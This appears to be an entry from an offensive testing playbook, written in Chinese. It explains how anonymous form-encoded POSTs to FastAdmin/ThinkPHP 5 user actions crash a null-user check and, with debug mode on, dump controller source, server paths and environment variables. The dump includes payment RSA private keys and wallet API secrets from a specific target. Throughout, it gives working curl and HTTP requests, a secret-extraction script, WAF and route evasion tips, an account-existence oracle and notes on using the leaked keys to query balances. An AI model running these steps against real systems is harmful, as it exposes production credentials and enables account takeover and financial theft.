# FastAdmin/ThinkPHP5：api/user 白名单动作未判空 → app_debug 500 页回显控制器业务源码 + 环境变量

## 一句话
免登录白名单里的「改绑手机/邮箱」动作，方法体开头就 `$user = $this->auth->getUser();`，紧接着用 `$user->id`。
未登录时 `getUser()` 返回 null，`->id` 抛未捕获 ErrorException；`app_debug=true` 的 ThinkPHP 5 把它渲染成完整 Debug 页，
把 **User.php 的真实源码逐行 + 绝对路径 + 调用栈 + 整页 Environment Variables** 一起回显。零凭据即可白盒化后端校验逻辑。

## 前置条件
- ThinkPHP 5.x + FastAdmin 衍生代码（`application/api/controller/User.php`、`common/library/Email.php`）
- `app_debug = true`（生产误配）
- 免登录白名单里存在 `changemobile` / `changeemail` 一类动作（FastAdmin 默认 `api/user/*` 常在此列）
- **请求体必须是 `application/x-www-form-urlencoded`**；JSON 体不被 `$this->request->post()` 解析，参数取到空，走 `!$mobile` 分支直接返回业务错误，不触发异常
- 不需要账号、Cookie、Token，全部是 POST，无写操作（改绑流程在抛异常处就断了）

## 步骤一：changemobile（主验证）
```http
POST /api/user/changemobile HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

mobile=19900000000&captcha=1
```
```bash
curl -sS --noproxy '*' -o live_changemobile.html -w '%{http_code} %{size_download}\n' \
  -X POST 'https://TARGET/api/user/changemobile' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile=19900000000&captcha=1'
```
实测回显（HTTP 500，67947 字节）关键段：
```
ErrorException [8] in User.php line 241
Trying to get property 'id' of non-object

  $user = $this->auth->getUser();
  $mobile = $this->request->post('mobile');
  $captcha = $this->request->post('captcha');
  if (!$mobile || !$captcha) { $this->error(__('Invalid parameters')); }
  if (!Validate::regex($mobile, "^1\d{10}$")) { $this->error(__('Mobile is incorrect')); }
  if (\app\common\model\User::where('mobile',$mobile)->where('id','<>',$user->id)->find()) {
      $this->error(__('Mobile already exists'));
  }
  $result = Sms::check($mobile, $captcha, 'changemobile');
  ...
  $verification = $user->verification; $verification->mobile = 1;

Call Stack:
  User->changemobile()  <- App::invokeMethod(App.php:342) <- App::module(610)
  <- App::exec(455) <- App::run(139) <- start.php:19
  <- /www/wwwroot/<deploy>/public/index.php:24
```
每次约 22 行源码，正好覆盖「取参 → 判空 → 正则 → 查重 → 验码 → 落 verification」整段，等价于把改绑逻辑白盒化。

## 步骤二：changeemail（同族第二处，用来证明是系统性缺陷）
```http
POST /api/user/changeemail HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

email=a@b.com&captcha=1
```
→ HTTP 500，`ErrorException in User.php line 206`，同一句 `Trying to get property 'id' of non-object`，
打印 L192-213，可见 `Ems::check($email, $captcha, 'changeemail')` 与 `Validate::is($email,"email")`。

## 步骤三：换库扩大面（同根因，不同文件）
```http
POST /api/ems/send HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

code[]=1
```
→ HTTP 500，`ErrorException [8] in Email.php line 63  未定义数组索引: mail_verify_type`，
回显 FastAdmin `Email::__construct()` 全文（`setServer(mail_smtp_host, ...)`、`setAuth(mail_from, mail_smtp_pass)` 等配置项名），
顺带说明该站点 `mail_verify_type` / `mail_smtp_*` 未配置 —— 邮件通道状态也是可利用情报（找回密码/通知链是否可走）。
同理 `POST /api/sms/send` 带 `mobile=...&event[]=register&captcha=1&rand_id=1` → `{"code":0,"msg":"发送失败，请检查短信配置是否正确"}`，
说明短信通道同样不可用：改绑所需的场景验证码无法自助获取。

## 补充：分支对照 —— 如何区分「白名单放行」与「走登录流程」（task#203 / finding#386）
同 action 在 `$user` 解引用之前有几道业务判断，用无害参数打这些分支即可证明**入口没有 token 中间件**：

| 请求体 | 回显 | 含义 |
|---|---|---|
| `mobile=abc&captcha=1` | 200 `{"code":0,"msg":"手机格式不正确"}` | 已进业务方法，正则先拦，未被 401 |
| `mobile=`（captcha 空） | 200 `{"code":0,"msg":"参数不正确"}` | 取参判空分支 |
| `email=notanemail&captcha=1` | 200 `{"code":0,"msg":"邮箱不正确"}` | changeemail 同构 |
| `mobile=19900000000&captcha=1` | 500 `Trying to get property 'id' of non-object` | 走完判空/正则，撞上 `$user->id` |

前三类 200 业务错误就是「免登录白名单」的反证；若全部返回 401/「请登录」，说明该动作其实要鉴权，换动作。
（这条分支对照还有一个用途：它给出精确的、不需要 $user 的响应文案，可用来判断目标是否真的解析了 form body。）

## 补充：同一响应页顺带泄露全量环境变量
实测该实例的 System Error 页在源码段之后还有完整的 **Environment Variables** 表，含第三方支付商户 RSA 私钥、链上/钱包 API key 与 secret、ADMIN_UID、以及部署绝对路径 `/www/wwwroot/<deploy>/`。
即：**一条匿名 form-urlencoded POST 可同时拿到业务源码 + 生产密钥**，不必依赖 id 628 的数组参数触发路径。
抽法：对保存下来的 HTML 直接 grep `Environment Variables` / `PHP_` / `_KEY` / `_SECRET`，按表格取值即可。
密钥原值只用于独立验活（如 id 726 的 YOP 签名、id 662 的 AVATA 只读测绘），**不要写进交付正文**。

## 判据（三选一即成立，建议两处以上）
1. HTTP 500 且 `Content-Type: text/html`，体积数万字节（普通业务错误是几百字节 JSON）；
2. 正文含 `ErrorException` + `Trying to get property '<字段>' of non-object` + `in <控制器>.php line N`；
3. 正文出现成段的 PHP 源码（`$this->` / `->where(` / `__('...')`）与 `Call Stack:`、`/www/wwwroot/...` 绝对路径、`Environment Variables` 表。

## 源码抽取
Debug 页把每个源码行放在 `<td class="code">` 中；不同版本 class 名有差异，退化方案是整体去标签后按异常行号附近截取。
```bash
python3 - <<'PY'
import re, html
h = open('live_changemobile.html', encoding='utf-8', errors='ignore').read()
for m in re.findall(r'<td class="code">(.*?)</td>', h, re.S):
    print(html.unescape(re.sub(r'<[^>]+>', '', m)))
PY
```
也可以直接 `grep -n -A3 -B3 'Sms::check\|Ems::check\|Validate::regex' live_changemobile.html`，够用就先收。

## 泄露物的用法（合规边界：只读判断，不改数据）
- `Sms::check($mobile,$captcha,'changemobile')` 的第三参数 = 验证码绑定场景 → 判断验证码能否跨场景复用、是否与手机号绑定；
- `Validate::regex(...)` → 拿到服务端精确正则，省掉参数格式试错；
- 「先查重、后验码」的顺序 → 可把 `mobile/email already exists` 当**存在性 oracle**（若错误文案可区分），无需先过验证码；
- `$user->verification` 的写入字段 → 了解改绑成功后的状态位；
- 绝对路径 → 只作为后续定位输入（如判断是否有可读备份），不要拿去做任意文件读取验证。

## 失败原因（别在这条路上耗）
- `app_debug=false`：只剩统一 500 / `{"message":"Server Error"}`，无常量、无源码 → 转同库 id 587。
- 发了 `Content-Type: application/json`：参数取不到 → 200 业务错误「Invalid parameters」，不触发。改回 form-urlencoded。
- 该动作实际要求登录：401 / 「请登录」/「令牌无效」→ 换同控制器其它白名单动作（`changemobile`、`changeemail`、`resetpwd`、`register` 一类）。
- 路由形式不同：试 `/index.php/api/user/changemobile`、`/api/user/changeMobile`（驼峰）、`/api/User/changemobile`。
- 异常被控制器 try/catch 或全局 handler 接管：grep 不到 `in User.php line` 与 `Call Stack` 就说明被接管，换接口，不要判「无漏洞」。
- WAF 对 `captcha`/`mobile` 关键字拦截：换参数值、加浏览器 UA，或先测一个确认存在的原生 action 做对照。

## 相关条目
- id 628：同目标的 app_debug **环境变量**泄露（数组参数 TypeError 触发），泄露支付/链上密钥；本条是**控制器源码**泄露（业务判空缺失触发），且实测同页也带环境变量表，两者可互相替代触发。
- id 726 / id 662：拿到泄露的商户 RSA 私钥 / 链上 API key 后的独立验活路径（YOP 签名查余额、AVATA 只读测绘）。
- id 587：app_debug 关闭/被接管时，ThinkPHP5 数组参数只回显 msg 里的类名与行号（low）。
- 本目标另有 `/api/Wallet/upload` 正常上传能力与 `file[]` 变体，见 id 628 正文的触发 B。